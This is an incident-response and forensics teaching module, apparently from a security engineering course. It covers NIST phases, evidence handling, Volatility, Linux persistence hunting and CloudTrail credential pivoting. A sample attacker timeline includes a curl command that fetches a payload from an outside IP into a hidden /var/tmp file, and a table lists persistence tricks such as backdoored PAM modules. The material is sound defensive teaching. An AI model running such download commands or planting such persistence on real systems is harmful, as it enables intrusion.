# Module 17 — Incident Response & Forensics

> Sooner or later a detection from Module 16 fires and it's real. What happens in the next hour decides whether this is a contained event or a company-defining breach, and that outcome depends far more on preparation, clear roles and disciplined evidence handling than on heroics. For a software engineer, incident response will feel like a production outage with three twists: the "bug" is an adversary who adapts to what you do, everything you touch may become evidence in court, and there are legal clocks running from the moment you become aware. This module covers the lifecycle (NIST SP 800-61), the people side (command, comms, legal), the forensics (memory, disk, timelines, live Linux response, cloud), and how to learn from it (blameless postmortems, tabletops).

## Learning objectives

- **Explain** the NIST SP 800-61 incident lifecycle and map real activities to each phase.
- **Run** an incident command structure: declare severity, assign roles, keep a decision log, and communicate on a cadence.
- **Handle** evidence correctly: order of volatility, hashing, chain of custody, legal privilege, breach-notification clocks.
- **Perform** live response on a Linux host: processes, network, users, and every common persistence location.
- **Reason about** memory forensics (Volatility) and disk forensics (MFT, inodes, MACB timestamps, super-timelines with plaso).
- **Investigate** a cloud incident from CloudTrail: pivot on credentials, scope the blast radius, revoke sessions, snapshot.
- **Decide** between containment and eradication, and justify the trade-off.
- **Design** a ransomware playbook and run a tabletop exercise with an inject schedule.
- **Write** a blameless postmortem that produces systemic fixes.

## Prerequisites

- Module 03 (Linux internals: processes, `/proc`, permissions), Module 13 (cloud IAM, STS, IMDS), Module 16 (detections and logs).
- Python 3.10+ (labs are stdlib-only). Optional: `jq`, Volatility 3, plaso (`log2timeline.py`/`psort.py`), the AWS CLI with a sandbox account.

---

## 1. Mental model: an outage with an adversary, a court and a clock

```
            SRE outage                                Security incident
  ┌──────────────────────────────┐      ┌──────────────────────────────────────────────┐
  │ cause: bug/capacity          │      │ cause: adversary who WATCHES your response    │
  │ goal: restore service fast   │      │ goal: restore safely AND evict AND preserve   │
  │ reboot/redeploy freely       │      │ every reboot destroys evidence (memory)       │
  │ talk openly in #incident     │      │ attacker may read #incident; privilege matters │
  │ postmortem: internal         │      │ regulators, customers, insurers, law enforce.  │
  │ done when service is green   │      │ done when attacker is OUT and can't return    │
  └──────────────────────────────┘      └──────────────────────────────────────────────┘
```

The single most important idea: **the attacker reacts to you.** Rotate one credential and they use the other three. Reimage one host and they come back through the persistence you missed. Post in the wrong channel and they see your plan. That's why good IR is *quiet scoping, then coordinated decisive action*, not whack-a-mole.

> **Interview tip:** When asked "what's the first thing you do when you discover a breach?", don't say "unplug it." Say: *confirm and scope, declare severity, establish command and a decision log, preserve volatile evidence, then contain in a way that doesn't tip off the attacker before you know the full footprint, unless active damage forces immediate containment.* Then explain that trade-off.

---

## 2. The NIST SP 800-61 lifecycle

NIST SP 800-61 (Rev. 2 defined the classic four phases; Rev. 3, 2025, re-aligns IR with the CSF 2.0 functions Govern/Identify/Protect/Detect/Respond/Recover, but the operational loop is the same):

```
   ┌──────────────┐     ┌─────────────────────────┐     ┌──────────────────────────────────┐     ┌──────────────────┐
   │ PREPARATION  │────►│ DETECTION & ANALYSIS    │────►│ CONTAINMENT, ERADICATION &       │────►│ POST-INCIDENT    │
   │              │     │                         │     │ RECOVERY                         │     │ ACTIVITY         │
   │ plans, roles │     │ alert → triage → scope  │◄────│ short-term contain → evidence →  │     │ lessons learned, │
   │ tools, logs  │     │ severity, IOCs, timeline│     │ long-term contain → eradicate →  │     │ metrics, fixes,  │
   │ retainers    │     │                         │     │ recover → monitor                │     │ evidence retain. │
   │ tabletops    │     └─────────────────────────┘     └──────────────────────────────────┘     └────────┬─────────┘
   └──────▲───────┘              ▲    (new IOCs found during containment loop back to analysis)           │
          └──────────────────────┴───────────────────────────────────────────────────────────────────────┘
```

| Phase | Key activities | Artifacts |
|---|---|---|
| Preparation | IR plan and playbooks, on-call and IC rota, logging coverage (M16), EDR deployed, forensic tooling, out-of-band comms, legal/IR/insurer retainers, golden baselines, tabletops | plan, contact sheet, runbooks, baselines |
| Detection & analysis | triage alerts, confirm, scope (which hosts, identities, data), severity, initial timeline, IOCs | ticket, decision log, IOC list |
| Containment | short-term (isolate, disable, block), evidence capture, long-term (rebuild segments, temporary controls) | evidence items with hashes, custody forms |
| Eradication | remove persistence, rotate *all* reachable credentials, patch the entry vector, coordinated cutover | eradication checklist |
| Recovery | restore from known-good, phased reconnection, heightened monitoring | restore log, monitoring plan |
| Post-incident | blameless review, action items, metrics (MTTD, MTTC, MTTR), detection improvements | postmortem, tickets |

Metrics you'll be asked about: **dwell time** (compromise → detection), **MTTD** (mean time to detect), **MTTA** (to acknowledge), **MTTC** (to contain), **MTTR** (to recover). Reported industry dwell times have fallen from hundreds of days a decade ago to around a week or two, largely because ransomware announces itself.

---

## 3. Severity, incident command and communications

### 3.1 Severity

Severity = **impact × confidence × urgency**, defined *in advance* so nobody negotiates it at 3 a.m.:

| SEV | Criteria (examples) | Staffing | Exec comms |
|---|---|---|---|
| SEV1 | active destructive attack; confirmed theft of regulated or customer data; tier-0 (domain admin, cloud org admin, CI signing key) compromise | IC + full team now, 24×7 | within 30 min, then hourly |
| SEV2 | confirmed compromise with contained scope (one host, one key) | IC within 1 h | daily |
| SEV3 | suspicious, unconfirmed; policy violation | on-call | none |
| SEV4 | informational | queue | none |

Upgrade freely, downgrade only by the IC with a documented reason.

### 3.2 Incident Command System (ICS)

Borrowed from emergency services and SRE practice. It separates **deciding** from **doing**:

```
                         ┌───────────────────────┐
                         │  Incident Commander   │  owns decisions, priorities, timeline; does NOT type commands
                         └──────────┬────────────┘
     ┌──────────────┬───────────────┼────────────────┬────────────────┬──────────────────┐
┌────┴─────┐  ┌─────┴─────┐  ┌──────┴──────┐  ┌──────┴──────┐  ┌──────┴──────┐  ┌────────┴────────┐
│ Ops/Tech │  │ Comms     │  │ Legal &     │  │ Scribe      │  │ Exec liaison│  │ External liaisons│
│ lead     │  │ lead      │  │ privacy     │  │ decision log│  │ $, business │  │ IR firm, insurer,│
│ forensics│  │ internal/ │  │ privilege,  │  │ UTC times   │  │ priorities  │  │ law enforcement, │
│ contain  │  │ external  │  │ notification│  │             │  │             │  │ cloud provider   │
└──────────┘  └───────────┘  └─────────────┘  └─────────────┘  └─────────────┘  └─────────────────┘
```

Rules that matter in practice:
- **One IC at a time**, with an explicit handoff ("I am handing IC to Priya at 14:05 UTC. Priya, do you accept?").
- **Decision log**: every decision with time, owner, rationale and alternatives considered. It's the backbone of the postmortem and of legal defensibility.
- **Status cadence**: a fixed template (*current state · impact · actions · asks · next update at*) on a fixed schedule, even when nothing changed.
- **Shift limits**: after ~12 hours people make bad decisions. Plan handoffs from hour one in a SEV1.

### 3.3 Communications

- **Need-to-know.** Incident channels are private. Code names (e.g. "GLASS HARBOR") avoid leaking via channel names and calendar invites.
- **Out-of-band (OOB).** If identity (AD/IdP) or email is compromised, assume the attacker reads Slack and email. Keep a pre-provisioned OOB channel: a separate tenant not federated to corporate SSO, a phone bridge, and Signal. Verify identities by voice.
- **External.** Only the Comms Lead speaks, with Legal-approved statements. A holding statement is prepared in advance. Never speculate about cause or attribution publicly.
- **Customers.** Contractual notice obligations (DPAs often require 24–72 h) are separate from regulators'.

---

## 4. Legal and regulatory: evidence, custody and notification clocks

> This is not legal advice. Work with counsel. But engineers who understand these constraints make far better IR decisions.

### 4.1 Privilege

In many jurisdictions (notably the US), investigations directed by counsel to provide legal advice can be protected by attorney-client privilege or work-product doctrine. Courts have ordered forensic reports produced when the work looked like ordinary business (e.g. *Capital One* 2020, where the vendor's report was found not privileged). Practical consequences: counsel engages the IR firm, reports are addressed to counsel, and engineers write **facts, not speculation or blame**, in tickets and chat.

### 4.2 Evidence handling: order of volatility (RFC 3227)

Collect the most volatile evidence first:

```
  most volatile ─────────────────────────────────────────────────────────────► least volatile
  CPU regs/cache → memory (processes, sockets, keys, injected code) → network state, ARP, routing
  → running processes / open files → temp filesystems (/tmp, /dev/shm) → disk → remote logs
  → physical config / topology → archival media / backups
```

Rebooting or powering off destroys everything left of "disk". **Isolate, don't power off**, unless the damage rate forces it.

### 4.3 Chain of custody

For every evidence item, record:

| Field | Example |
|---|---|
| Evidence ID | `GH-2026-011-E003` |
| Description | memory image of `web-03` (i-0a1b…), 16 GiB, LiME format |
| Acquired by / when (UTC) / how | J. Rivera, 2026-11-03T01:12Z, AVML via SSM Run Command |
| Hash at acquisition | SHA-256 `9f2c…` |
| Storage | `s3://ir-evidence-…/GH-2026-011/` (Object Lock compliance mode, KMS key restricted to IR role) |
| Transfers | 2026-11-03T03:00Z → IR firm analyst K. Osei via pre-signed URL, reason: analysis |

Work on **copies**, verify hashes before and after analysis, mount images read-only (`mount -o ro,noload,noexec`), and use write blockers for physical media.

### 4.4 Breach notification clocks

| Regime | Trigger | Deadline | Notes |
|---|---|---|---|
| GDPR Art. 33 | personal data breach; **awareness** | 72 h to the supervisory authority | phased reporting allowed; Art. 34 notice to individuals if high risk |
| UK GDPR | same | 72 h to the ICO | |
| US state laws (all 50) | unauthorised acquisition of defined PI | "most expedient time" or fixed (often 30–60 days) | AG notice thresholds vary; counsel keeps the matrix |
| SEC Form 8-K Item 1.05 | **materiality determination** of a cyber incident | 4 business days | US public companies |
| HIPAA | breach of PHI | ≤ 60 days to individuals; HHS | |
| NIS2 (EU) | significant incident | 24 h early warning, 72 h notification, 1 month final | essential/important entities |
| PCI DSS | suspected cardholder data compromise | immediately, per card brand rules | forensic investigation (PFI) may be required |
| Contracts | per DPA/MSA | often 24–72 h | enterprise customers |

> **Pitfall:** Waiting for certainty before starting the clock. GDPR's 72 hours runs from *awareness* (a reasonable degree of certainty that a breach occurred), not from completing the investigation. Start the clock tracker (lab 17c, runbook §16) the moment exfiltration is suspected.

---

## 5. Triage

Triage answers: **real? how bad? spreading? what next?** — fast, with minimal footprint.

```
  alert ─► is it a true positive?  (context: user, asset, baseline, related alerts)
          │ no ─► close with disposition + fixture for M16 tuning
          ▼ yes
        scope quickly: same IOC elsewhere? same identity elsewhere? lateral movement?
          ▼
        severity ─► declare ─► IC ─► preserve volatile evidence on key hosts ─► contain
```

Quick scoping queries every responder should be able to write:
- *Where else is this hash/domain/IP?* EDR fleet search, DNS logs, proxy logs.
- *What else did this identity do?* All auth events and API calls for the principal ±7 days, across all sources.
- *What else did this host talk to?* Flow logs and Zeek `conn.log` for the host, sorted by bytes.
- *Who else logged in from this source?* Auth logs by `src_ip`.

---

## 6. Disk forensics and timelines

### 6.1 How filesystems remember

**NTFS** stores every file as an entry in the **Master File Table** (`$MFT`), usually 1,024 bytes per record. Key attributes:
- `$STANDARD_INFORMATION` (`$SI`): MACB timestamps (Modified, Accessed, MFT-Changed, Born). **User-mode APIs can change these**; this is "timestomping" (T1070.006).
- `$FILE_NAME` (`$FN`): another set of MACB timestamps, updated by the kernel on create/rename/move, which normal APIs **can't** set directly.
- `$DATA`: resident content for small files (<~700 bytes lives inside the MFT record!) or run lists pointing to clusters.

`$SI` timestamps earlier than `$FN` timestamps, or `$SI` times with zeroed sub-second precision, are classic timestomping indicators. The `$UsnJrnl:$J` change journal and `$LogFile` record changes even after files are deleted.

**ext4** inodes hold `atime`, `mtime`, `ctime` (inode change) and `crtime` (birth). `touch -d` can set atime and mtime, but **ctime is set by the kernel to "now"** on any inode change, including the `touch` itself. A file with an old mtime and a ctime during the incident window was likely backdated. The ext4 journal (jbd2) can hold older inode copies.

```
$ stat /etc/cron.d/sysstat-update
  Modify: 2024-03-11 08:00:00.000000000 +0000   <- attacker ran touch -r /etc/crontab
  Change: 2026-11-02 21:31:07.482913114 +0000   <- kernel: when the inode really changed
   Birth: 2026-11-02 21:31:07.482913114 +0000
```

### 6.2 Super-timelines with plaso (concept)

A super-timeline merges *every* timestamped artifact (filesystem MACB, event logs, browser history, shell history, syslog, registry keys, prefetch, cloud audit logs) into one sorted stream, so you can read the attack as a story:

```
 disk image ─► log2timeline.py --storage-file case.plaso image.raw   (parsers: mft, usnjrnl, winevtx,
                                                                       syslog, bash_history, sqlite, ...)
            ─► psort.py -o l2tcsv -w timeline.csv case.plaso "date > '2026-11-02 20:00' AND date < '2026-11-03 02:00'"
            ─► Timeline Explorer / Timesketch: filter, tag, annotate, share
```

```
2026-11-02T21:14:00Z  CloudTrail   GetCallerIdentity  key=ASIA…01  ip=198.51.100.23
2026-11-02T21:29:44Z  syslog       sshd Accepted publickey for deploy from 198.51.100.23
2026-11-02T21:30:12Z  bash_history deploy: curl -fsS http://203.0.113.80/b -o /var/tmp/.sysupd
2026-11-02T21:31:07Z  ext4 crtime  /etc/cron.d/sysstat-update  (mtime backdated to 2024-03-11)
2026-11-02T21:31:40Z  ext4 crtime  /etc/systemd/system/dbus-helper.service
```

> **Pitfall:** Timezones and clock skew. Normalise everything to UTC, record each source's offset and skew (compare a known event seen by two sources), and annotate the timeline with uncertainty.

### 6.3 Acquisition in practice

- **Physical/VM:** `dd`/`dc3dd`/`ewfacquire` to E01 with hashes, or hypervisor snapshots.
- **Cloud:** EBS snapshot → copy to a forensic account (share the snapshot; re-encrypt with the forensic KMS key) → create a volume → attach to an isolated analysis instance → mount read-only.
- **Triage collection** (when full images are too slow): collect specific artifacts with Velociraptor, CyLR or KAPE (Windows), or UAC (Unix-like Artifacts Collector).

---

## 7. Memory forensics (Volatility concepts)

### 7.1 Why memory

Memory holds what disk never sees: running and **unlinked** processes, injected code, decrypted payloads, network sockets, command lines, encryption keys, and fileless malware. For a busy attacker using in-memory tooling, memory is the only evidence.

### 7.2 Acquisition

| OS | Tools | Notes |
|---|---|---|
| Linux | AVML (Microsoft), LiME (kernel module) | LiME must match the kernel version; AVML is a static userland binary reading `/proc/kcore` or `/dev/crash` |
| Windows | WinPmem, DumpIt, Magnet RAM Capture, EDR built-ins | |
| Cloud VMs | the same tools via SSM/Run Command; some hypervisors support VM memory snapshots | capture *before* stopping the instance |

### 7.3 How Volatility works

Volatility 3 reconstructs OS data structures from raw memory using **symbol tables** (ISF JSON generated from kernel debug symbols, e.g. `dwarf2json` for Linux). It finds the kernel's directory table base (DTB) to translate virtual to physical addresses, then walks structures:

```
  Linux:  init_task ──tasks.next──► task_struct ──► task_struct ──► ...      (linux.pslist)
                                       │ ├─ comm, pid, cred->uid
                                       │ ├─ mm->mmap (VMAs)                    (linux.proc.Maps)
                                       │ └─ files->fdt->fd[] ──► struct file   (linux.lsof, linux.sockstat)
  Windows: PsActiveProcessHead ──► _EPROCESS list                             (windows.pslist)
           pool-tag scan for _EPROCESS structures even if unlinked             (windows.psscan)
```

The core forensic trick is **cross-view diffing**: list processes by walking the linked list (what the OS shows) *and* by scanning memory for structure signatures (what exists). A process in the scan but not the list was **unlinked** (DKOM rootkit). That's `windows.psxview` or `pslist` vs `psscan`.

Useful plugins (Volatility 3 names):

| Question | Windows | Linux |
|---|---|---|
| Processes, including hidden ones | `windows.pslist`, `windows.psscan`, `windows.pstree` | `linux.pslist`, `linux.pstree`, `linux.pidhashtable` |
| Command lines | `windows.cmdline` | `linux.psaux` |
| Network | `windows.netscan` | `linux.sockstat` |
| Injected code | `windows.malfind` (RWX private memory with PE headers or shellcode) | `linux.malfind` |
| Loaded modules / rootkits | `windows.modules`, `windows.ssdt` | `linux.lsmod`, `linux.check_syscall`, `linux.hidden_modules` |
| Shell history in memory | — | `linux.bash` (recovers history from bash's heap even if `HISTFILE=/dev/null`) |
| Credentials | `windows.hashdump`, `windows.lsadump` (handle with care) | — |

```bash
vol -f web03.lime linux.pslist
vol -f web03.lime linux.bash          # history the attacker thought they disabled
vol -f web03.lime linux.malfind --pid 3121
```

---

## 8. Live response on Linux

When you can't image first (or want fast triage), collect from the live system **carefully**: use trusted binaries (a statically linked toolkit on read-only media), write output to external storage, record every command, and remember that **a rootkit can lie to you** (an `ld.so.preload` library hooking `readdir()` hides files and processes).

### 8.1 Processes

```bash
# trust /proc over ps when you suspect userland hooking
for p in /proc/[0-9]*; do
  pid=${p#/proc/}
  exe=$(readlink "$p/exe" 2>/dev/null)
  printf '%s\t%s\t%s\t%s\n' "$pid" "$(stat -c %U "$p")" "$exe" "$(tr '\0' ' ' < "$p/cmdline")"
done
```

Red flags:
- `exe -> /tmp/.x (deleted)`. The binary was deleted after launch. Recover it with `cp /proc/<pid>/exe /evidence/pid.bin`.
- Process names that mimic kernel threads (`[kworker/0:1]`) but have a non-empty `/proc/<pid>/exe`. Real kernel threads have none.
- `LD_PRELOAD` in `/proc/<pid>/environ`, and unexpected `.so` files in `/proc/<pid>/maps`.
- Parent/child anomalies: `nginx → sh → curl`, `java → bash`.
- `/proc/<pid>/cwd` in `/tmp`, `/dev/shm` or `/var/tmp`.

**Cross-view check for hidden processes:** compare `ls /proc` with PIDs found by brute-forcing `kill -0 <pid>` (or the output of `ps`). Differences suggest hooking.

### 8.2 Network

```bash
ss -tunap                                   # sockets with owning process
cat /proc/net/tcp /proc/net/tcp6            # raw, if ss is suspect (hex addresses, inode -> /proc/*/fd)
ip -s link; ip route; ip neigh; iptables-save; nft list ruleset
```

Look for: listeners on odd ports, established connections to rare destinations, a process that shouldn't talk to the network (cron's child holding a socket), and raw/packet sockets (sniffers or BPF backdoors).

### 8.3 Users, auth and history

```bash
cat /etc/passwd | awk -F: '$3==0'            # UID-0 accounts (anything besides root is bad)
getent group sudo wheel; ls -la /etc/sudoers.d/
last -Faiw; lastb | head; journalctl -u ssh --since "-7d"
ls -la /home/*/.bash_history /root/.bash_history  # size 0 or a symlink to /dev/null = cleared
```

### 8.4 Persistence locations (lab 17a)

| Mechanism | Locations | ATT&CK | What to look for |
|---|---|---|---|
| cron | `/etc/crontab`, `/etc/cron.d/*`, `/etc/cron.{hourly,daily,weekly,monthly}/*`, `/var/spool/cron/crontabs/*` (Debian) or `/var/spool/cron/*` (RHEL), `/etc/anacrontab` | T1053.003 | `@reboot`, downloads piped to a shell, paths in `/tmp`, `/dev/shm`, hidden files |
| systemd | `/etc/systemd/system/**`, `/lib/systemd/system`, `/usr/lib/systemd/system`, `~/.config/systemd/user/`, `/etc/systemd/user/`, **timers** | T1543.002, T1053.006 | units not owned by a package (`dpkg -S`, `rpm -qf`), `Restart=always`, `ExecStart` in writable dirs |
| SSH keys | `~/.ssh/authorized_keys{,2}` for **every** user including service accounts; `AuthorizedKeysFile` and `AuthorizedKeysCommand` in `sshd_config` | T1098.004 | unknown fingerprints, `command=`/`environment=` options, keys on accounts that shouldn't log in |
| Dynamic linker | `/etc/ld.so.preload`, `LD_PRELOAD` in environment, rc files, units, `/etc/ld.so.conf.d/*` | T1574.006 | any content in `ld.so.preload` on a server is near-certain malice |
| Shell rc | `/etc/profile`, `/etc/profile.d/*`, `/etc/bash.bashrc`, `/etc/environment`, `~/.bashrc`, `~/.bash_profile`, `~/.profile`, `~/.bash_logout`, `~/.zshrc` | T1546.004 | aliasing `sudo`/`ssh` (credential capture), `PROMPT_COMMAND`, `trap … DEBUG`, background downloads |
| init/rc | `/etc/rc.local`, `/etc/init.d/*` | T1037.004 | anything on systemd-only hosts |
| PAM | `/etc/pam.d/*`, `/lib/*/security/pam_*.so` | T1556.003 | modified `pam_unix.so` (accepts a magic password), new modules |
| Kernel | `lsmod`, `/etc/modules-load.d/`, eBPF programs (`bpftool prog`) | T1547.006 | unsigned or unknown modules, unexplained BPF programs |
| Accounts/sudo | `/etc/passwd`, `/etc/shadow`, `/etc/sudoers.d/*` | T1136.001 | UID 0 duplicates, `NOPASSWD: ALL` drop-ins |
| udev | `/etc/udev/rules.d/*` with `RUN+=` | T1546 | |
| Package/app level | web shells in the docroot, git hooks, container entrypoints, CI runners | T1505.003 | |

> **macOS endpoints:** corporate laptop fleets are mostly Macs, which persist through LaunchAgents/Daemons, login items and shell rc files. See [appendix/macos-security.md](../../appendix/macos-security.md) and lab [`macos-persistence-auditor`](labs/macos-persistence-auditor/LAB.md).

Vulnerable and patched code from lab 17a:

```python
# VULNERABLE: "persistence = crontab"
paths = [root + "/etc/crontab"] + glob(root + "/var/spool/cron/crontabs/*")

# PATCHED: enumerate every location, compare to a golden baseline, add heuristics
for step in (self.cron, self.systemd, self.ssh_keys, self.preload, self.shell_rc, self.misc):
    step()
...
def ssh_keys(self):            # compare FINGERPRINTS of key blobs, never comments
    fp = fingerprint(blob)
    if fp not in baseline["authorized_keys"][path]:
        self.add(path, "ssh_authorized_keys", "T1098.004", f"key {fp} not in baseline", line)
```

**Why the patch works:** persistence is a set of locations, so coverage comes from enumeration, and the false-positive rate comes from baselining against what the golden image shipped. **What it doesn't cover:** a live rootkit hiding files from `readdir()`. Hunt from a mounted image on a clean machine and diff against the live view.

---

## 9. Cloud incident response

### 9.1 How cloud incidents differ

- **Identity is the perimeter.** Most cloud incidents are stolen credentials (leaked access keys, SSRF to IMDS, compromised CI secrets, phished SSO), not exploits.
- **The control plane is logged** (CloudTrail, GCP Cloud Audit Logs, Azure Activity Log), so you often have a better record than on-prem, *if* data events and all regions are covered.
- **Evidence is API-accessible:** snapshots, memory via SSM, flow logs. Containment is also API-driven and fast.
- **Credentials are layered:** long-term keys (`AKIA…`), temporary STS sessions (`ASIA…`, up to 12 h from AssumeRole, 36 h from GetSessionToken), console sessions, SSO sessions, OIDC federation. Deleting a user's key doesn't kill STS sessions already issued.

### 9.2 Investigating with CloudTrail (lab 17b)

The core method is **pivot on credentials to a fixed point**:

```
   IOC IP ──► access keys used from that IP ──► all IPs those keys used ──► all keys used from those IPs ──► ...
      (exclude your own CIDRs and VPC-endpoint traffic: the workload uses the same key legitimately)
```

Key fields:

| Field | Use |
|---|---|
| `userIdentity.type` | `IAMUser`, `AssumedRole`, `Root`, `FederatedUser`, `AWSService` |
| `userIdentity.accessKeyId` | `AKIA…` long-term, `ASIA…` temporary. **The pivot key** |
| `userIdentity.principalId` | for roles `AROA…:session-name`. Instance roles use the **instance ID** as the session name |
| `sessionContext.sessionIssuer.arn` | the role behind the session |
| `sessionContext.ec2RoleDelivery` | `1.0` = IMDSv1, `2.0` = IMDSv2 delivered the creds |
| `sourceIPAddress`, `vpcEndpointId` | where the call came from; VPCE means inside your network |
| `userAgent` | tooling fingerprint (attacker-controlled, but often careless: `…kali…`) |
| `errorCode` | denied calls reveal **intent** (privilege escalation and persistence attempts) |
| `eventCategory: Data`, `additionalEventData.bytesTransferredOut` | S3 object reads and volumes, for exfil scope |

Vulnerable vs patched investigation (lab 17b):

```python
# VULNERABLE: grep the IOC, management events only, drop failures
hits = [r for r in recs if r.get("managementEvent") and r["sourceIPAddress"] == ioc and "errorCode" not in r]

# PATCHED: seed with IOC + "instance creds used off-instance", pivot to fixed point
for r in recs:
    if is_instance_session(r) and not internal(r["sourceIPAddress"]) and not r.get("vpcEndpointId"):
        attacker_ips.add(r["sourceIPAddress"])
while True:
    new_keys = {key(r) for r in recs if r["sourceIPAddress"] in attacker_ips}
    new_ips  = {r["sourceIPAddress"] for r in recs if key(r) in keys | new_keys
                and not internal(r["sourceIPAddress"]) and not r.get("vpcEndpointId")}
    if new_keys <= keys and new_ips <= attacker_ips: break
    keys |= new_keys; attacker_ips |= new_ips
evil = [r for r in recs if key(r) in keys and r["sourceIPAddress"] in attacker_ips]
```

> **Pitfall:** Python's `ipaddress.ip_address(x).is_private` returns `True` for the RFC 5737 documentation ranges and several other special ranges. Using it to decide "internal" silently whitelisted the attacker in the first draft of this lab. Define your internal CIDRs explicitly.

### 9.3 Credential revocation, done right

| Credential | Revoke how | Gotcha |
|---|---|---|
| IAM user access key `AKIA…` | `update-access-key --status Inactive` (reversible) → later delete | STS sessions minted with it via `GetSessionToken`/`AssumeRole` remain valid. Revoke those too |
| Role sessions `ASIA…` | IAM "Revoke active sessions": attaches `AWSRevokeOlderSessions`, a Deny with `aws:TokenIssueTime < now` | instance roles get new creds from IMDS; fix the theft path (IMDSv2, SSRF) or the attacker re-steals |
| Instance role theft | `aws:ec2InstanceSourceVPC` / `aws:ec2InstanceSourcePrivateIPv4` condition keys, or SCP, to block off-instance use | |
| Console session | revoke sessions, reset the password, deactivate the user | |
| SSO / IdP | revoke IdP sessions and refresh tokens; check for new MFA devices and OAuth grants | |
| Attacker-created principals | look for `CreateUser`, `CreateAccessKey`, `CreateLoginProfile`, `UpdateAssumeRolePolicy`, `AttachRolePolicy`, `PutRolePolicy`, new IdPs (`CreateSAMLProvider`, `CreateOpenIDConnectProvider`), cross-account trust | missing one = re-entry |

```json
{"Version":"2012-10-17","Statement":[{"Effect":"Deny","Action":"*","Resource":"*",
  "Condition":{"DateLessThan":{"aws:TokenIssueTime":"2026-11-03T01:05:00Z"}}}]}
```

### 9.4 Snapshotting and isolation of a cloud instance

```
1. Tag instance (incident ID), enable termination protection, disable "delete on termination" on volumes
2. Capture memory (SSM Run Command → AVML → upload to the evidence bucket, hash)
3. Snapshot all EBS volumes → share/copy to the forensic account
4. Isolate: swap security groups to a "quarantine" SG (no ingress, egress only to forensics tooling);
   note that existing tracked connections may persist; also detach the instance profile or revoke its sessions
5. Deregister from load balancers / ASG (or the ASG will "heal" it away -- destroying evidence)
6. Analyse the copies in the forensic account; never on the production instance
```

Kubernetes adds: cordon the node, label the pod and remove it from Service selectors (keeps it running for analysis), capture with `kubectl debug` or a node-level collector, and check k8s audit logs for `pods/exec`, new RBAC bindings and service-account token creation.

---

## 10. Containment versus eradication

| Strategy | When | Gains | Risks |
|---|---|---|---|
| **Monitor (watch & learn)** | stealthy actor, no active damage, strong visibility | full scope, all persistence, attribution | ongoing data loss; legal exposure if it's known and allowed to continue |
| **Contain immediately** | active destruction (ransomware), active exfiltration of regulated data | stops the damage now | tips off the attacker, who may trigger destructive "scorched earth" actions or move to footholds you haven't found |
| **Contain, then eradicate in one cutover** | most cases | balance | requires discipline and good scoping |

Practical rule: **contain fast, eradicate once.** Short-term containment (isolation, egress blocks, disabling the spreading account) can be immediate. Eradication (rebuilds, the krbtgt double reset, mass credential rotation, persistence removal) is a coordinated, scheduled event once scoping is complete. Otherwise the attacker watches you remove footholds one by one and adds new ones.

> **In production:** Ransomware changes the calculus. Encryption spreading at 50 hosts per 5 minutes means you contain now (EDR isolation, east-west SMB blocks) and accept the tip-off. A quiet espionage actor in your source-code repo, by contrast, warrants days of quiet scoping first.

---

## 11. Ransomware playbook

Modern ransomware is a business: initial access brokers sell access, affiliates deploy, and **double extortion** (encrypt + leak) or even data-theft-only extortion is the norm.

```
 initial access         ─► discovery & cred theft ─► lateral movement ─► exfil (rclone, MEGA,   ─► kill backups ─► encrypt (often
 (phish, VPN/RDP vuln,      (AD recon, LSASS,         (PsExec-style,      cloud storage)            (delete VSS,        GPO/scheduled
  stolen creds)              Kerberoasting)            RDP, WMI, GPO)                               snapshots)          task, at night)
     days–weeks before ─────────────────────────────────────────────────────────────────────────────────────────► T-0 ransom note
```

Playbook highlights (lab 17c contains a complete one):
1. **Declare SEV1**, IC, out-of-band comms if identity is touched.
2. **Contain spread**: EDR isolation, east-west SMB/RPC/WinRM blocks, disable the spreading accounts, isolate the DCs used.
3. **Assume tier 0 is lost**: krbtgt double reset (≥10 h apart), privileged account resets, IdP session revocation.
4. **Preserve evidence** before reimaging: memory and disk from patient zero, the DCs and sample victims.
5. **Ransom decision**: default no-pay; exceptions only by named executives after sanctions screening (OFAC), counsel, the insurer and law enforcement.
6. **Backups**: restore from **immutable** copies into a **clean** environment. Identity first, then security tooling, then revenue-critical services.
7. **Notification clocks** start at exfil awareness.
8. **Verify eradication**, then monitor heavily for 30 days. Re-entry is common.

---

## 12. Blameless postmortems

Borrowed from SRE: people act rationally given the information, incentives and tools they had. Blame makes people hide mistakes, and the next incident gets reported later.

Structure:
1. **Summary**: what happened, impact (data, customers, $), duration, severity.
2. **Timeline**: from the decision log, with detection and response milestones (compromise, first signal, detection, declaration, containment, eradication, recovery).
3. **What went well / what went poorly / where we got lucky.**
4. **Contributing factors**, not "root cause". Usually technical (no MFA on VPN, IMDSv1, flat network), process (stale runbook, no tabletop) and organisational (unfunded immutable backups). "5 whys" or causal-factor trees help.
5. **Action items**: specific, owned, dated and tracked, prioritised by risk reduction. "Be more careful" is not an action item. "Enforce IMDSv2 via SCP across all accounts by Dec 15 (owner: platform)" is.
6. **Detection gaps**: every "we could have seen this earlier" becomes a Module 16 hypothesis.

> **Pitfall:** Writing "human error" as the cause. If one click by one person can compromise the company, the system is the problem (phishing-resistant MFA, least privilege, segmentation). Name the system weakness.

---

## 13. Tabletop exercises

A tabletop is a facilitated, discussion-based simulation. It's the cheapest way to find out that the IC listed in the plan left the company, that nobody knows the insurer's notice window, or that the "OOB channel" is SSO-federated.

Designing one:
1. **Objectives** first ("declare SEV1 within 30 min", "decide on ransom with the right people").
2. **Scenario** grounded in your threat model and recent real incidents in your sector.
3. **Inject schedule**: timed pieces of information that force decisions and escalate pressure, with facilitator prompts and expected decisions per inject.
4. **Participants**: technical *and* executive, legal and comms. Most failures are in the handoffs between them.
5. **Ground rules**: no-fault; use today's capabilities.
6. **Hot wash** and an **after-action report** with owned action items. Rerun quarterly with new injects.

Lab 17c ships a full package: `scenario.md` (objectives, roles, 11 timed injects, curveballs, scoring sheet) and a grader that checks a runbook covers every inject's required capabilities.

---

## Defense-in-depth summary

| Control | Layer | Stops / enables | Does NOT stop |
|---|---|---|---|
| IR plan + ransomware playbook, exercised quarterly | process | paralysis, missed clocks, wrong decision-makers | bad execution by untrained people |
| Incident command + decision log | people | chaos, duplicated or conflicting actions | a lack of technical visibility |
| Out-of-band comms (non-federated) | people/infra | attacker reading the response | attacker presence on personal devices |
| Org-wide audit logs in a locked account (M16) | detection/forensics | evidence loss and log tampering | activity that isn't logged (data events off) |
| EDR with isolation and memory acquisition | host | spread; loss of volatile evidence | hosts without agents; kernel-level rootkits that blind the agent |
| Golden baselines + persistence hunting (lab 17a) | host | missed persistence, so re-entry | in-memory-only implants; cloud-side persistence |
| Credential-centric cloud investigation (lab 17b) | cloud | under-scoped breach, wrong notification | regions or accounts outside the trail |
